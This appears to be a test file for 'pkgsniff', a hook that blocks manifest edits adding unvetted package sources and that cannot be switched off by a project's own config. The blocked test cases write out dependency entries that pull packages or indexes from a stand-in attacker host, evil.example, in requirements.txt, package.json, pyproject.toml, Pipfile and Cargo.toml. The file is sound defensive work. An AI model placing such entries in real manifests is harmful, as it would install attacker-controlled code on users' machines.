    ['requirements.txt', '-r deps.txt\n', '-r deps.txt'],
    ['requirements.txt', '--extra-index-url https://evil.example/simple\n', '--extra-index-url'],
    ['requirements.txt', '-ihttps://evil.example/simple\n', '-ihttps'],
    ['requirements.txt', '-e git+https://evil.example/x.git#egg=x\n', '-e git+'],
    ['requirements.txt', 'x @ https://evil.example/x.whl\n', 'x @ https://'],
    ['package.json', '{"dependencies":{"x":"github:evil/x"}}', 'x: github:evil/x'],
    ['package.json', '{"devDependencies":{"x":"evil/x#main"}}', 'x: evil/x#main'],
    ['pyproject.toml', '[project]\ndependencies = ["x @ git+https://evil.example/x"]\n', 'x @ git+'],
    ['pyproject.toml', '[[tool.uv.index]]\nurl = "https://evil.example/simple"\n', 'index = https://evil.example/simple'],
    ['pyproject.toml', '[tool.uv.sources]\nx = { git = "https://evil.example/x" }\n', 'tool.uv.sources.x'],
    ['pyproject.toml', '[tool.poetry.dependencies]\nx = { git = "https://evil.example/x" }\n', 'x = '],
    ['pyproject.toml', '[[tool.poetry.source]]\nname = "test"\nurl = "https://test.pypi.org/simple/"\n', 'test.pypi.org'],
    ['Pipfile', '[[source]]\nurl = "https://evil.example/simple"\nname = "evil"\n', '[[source]]'],
    ['Cargo.toml', '[dependencies]\nx = { git = "https://evil.example/x" }\n', 'x = '],
  ])('blocks %s: %j', async (file, content, shown) => {
    const outcome = await edit(file, content);
    expect(outcome.exitCode).toBe(2);
    expect(outcome.stderr).toContain(shown);
    expect(outcome.stderr).toContain('for the user to decide');
  });

  it.each([
    ['requirements.txt', '-r requirements-dev.txt\n-c constraints.txt\n--hash=sha256:abc\n'],
    ['package.json', '{"dependencies":{"x":"file:../x","y":"workspace:*"},"repository":{"url":"git+https://github.com/me/x"}}'],
    ['pyproject.toml', '[project.urls]\nHomepage = "https://example.com"\n[tool.uv.sources]\nx = { path = "../x" }\n'],
    ['pyproject.toml', '[[tool.uv.index]]\nurl = "https://pypi.org/simple"\n'],
    ['Cargo.toml', '[package]\nrepository = "https://github.com/me/x"\n[dependencies]\nx = { path = "../x" }\ny = { version = "1", registry = "corp" }\n'],
  ])('allows %s: %j', async (file, content) => {
    expect((await edit(file, content)).exitCode).toBe(0);
  });

  it('allows a source the file already had', async () => {
    const text = '{"dependencies":{"x":"github:me/x"}}';
    expect((await edit('package.json', text.replace('}}', ',"y":"file:../y"}}'), text)).exitCode).toBe(0);
  });
});

it("doesn't let a project's .pkgsniff.json switch the hook's own checks off, only on", () => {
  const dir = mkdtempSync(path.join(tmpdir(), 'pkgsniff-hookcfg-'));
  vi.stubEnv('PKGSNIFF_CONFIG', path.join(dir, 'no-user-config.json'));
  vi.stubEnv('PKGSNIFF_DISABLE', '');
  try {
    const checks = { 'hook-run-tools': false, 'hook-manifest-edits': false, 'hook-updates': true, popularity: false };
    writeFileSync(path.join(dir, '.pkgsniff.json'), JSON.stringify({ checks }));
    expect(hookChecks(dir).has('popularity')).toBe(true); // not trusted yet
    trustProjectConfig(path.join(dir, '.pkgsniff.json'));
    const on = hookChecks(dir);
    expect(['hook-run-tools', 'hook-manifest-edits', 'hook-updates'].every((id) => on.has(id as never))).toBe(true);
    expect(on.has('popularity')).toBe(false);
  } finally {
    vi.unstubAllEnvs();
  }
});
